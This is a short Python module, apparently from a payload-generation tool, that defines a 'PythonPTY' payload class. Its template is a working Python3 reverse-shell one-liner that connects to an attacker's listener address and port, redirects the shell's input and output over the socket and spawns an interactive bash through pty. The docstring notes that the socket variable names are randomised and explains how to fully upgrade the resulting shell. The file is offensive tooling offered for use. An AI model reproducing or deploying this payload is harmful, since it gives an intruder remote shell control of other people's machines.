"""Python3 PTY reverse shell - spawns an interactive shell on connect.

This is the classic `pty.spawn` one-liner with randomised socket-variable
naming. Drops you straight into an almost-interactive shell, which can
then be fully upgraded with `stty raw -echo; fg`.
"""

from payloads.base import Payload


class PythonPTY(Payload):
    name = "python_pty"
    os = "linux"
    category = "terminal"
    description = "Python3 reverse shell that spawns a PTY shell on connect."
    language = "python"

    vars = ["VAR_S"]

    template = (
        "python3 -c 'import socket,os,pty;"
        "{{VAR_S}}=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        "{{VAR_S}}.connect((\"{{LIP}}\",{{LPORT}}));"
        "[os.dup2({{VAR_S}}.fileno(),fd) for fd in (0,1,2)];"
        "pty.spawn(\"/bin/bash\")'"
    )
